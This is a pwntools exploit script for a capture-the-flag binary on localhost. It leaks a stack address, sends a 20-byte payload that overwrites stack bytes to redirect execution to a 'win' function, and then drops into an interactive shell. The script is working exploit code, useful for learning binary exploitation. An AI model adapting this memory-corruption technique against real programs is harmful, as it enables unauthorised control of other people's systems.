from pwn import *

binary_name = "./chall"
remote_name = "localhost"
remote_port = 10004
libc_name = "libc.so.6"

context.terminal = ["tmux", "splitw", "-h"]

REMOTE = 0
LOCAL = 1
DEBUG = 2


def conn(exploit_target=0) -> remote | process:
    if exploit_target == 0:
        return remote(remote_name, remote_port)

    if exploit_target == 1:
        return process(binary_name)

    if exploit_target == 2:
        return gdb.debug(
            binary_name,
            gdbscript="""
        b main
        b *vuln+0xae
        c
        """,
        )

    return remote(remote_name, remote_port)


io = conn(exploit_target=REMOTE)

elf = ELF(binary_name)
# libc = ELF(libc_name)

# rop = ROP(elf)
# pop_rdi = rop.find_gadget(["pop rdi", "ret"]).address


def exploit(io: remote | process):
    try:
        io.recvuntil(b"swap point is ")
        stack = int(io.readline()[:-1], 16)

        swap_point_offset = 0x10
        return_addr_offset = 0x28

        print(hex(stack))

        payload = b"a" * 0x10
        payload += p8((stack + swap_point_offset - 0x11) & 0xFF)
        payload += p8((stack + swap_point_offset - 0x12) & 0xFF)
        payload += p8((stack + return_addr_offset - 0x13) & 0xFF)
        payload += p8((elf.symbols["win"] + 1) & 0xFF)

        assert len(payload) == 20
        assert stack & 0xFF <= 0xFF - return_addr_offset - 0x13

        io.sendlineafter(b": ", payload)

        # io.sendlineafter(b": ", str(len(payload)).encode())s

        # io.sendline(b"echo test")
        # io.recvuntil(b"test")

        io.interactive()
        return 0
    except Exception as e:
        print(e)
        return 1


exploit(io)

# while True:
#     io = conn(exploit_target=DEBUG)
#     if exploit(io):
#         io.close()
#         continue
#     else:
#         break
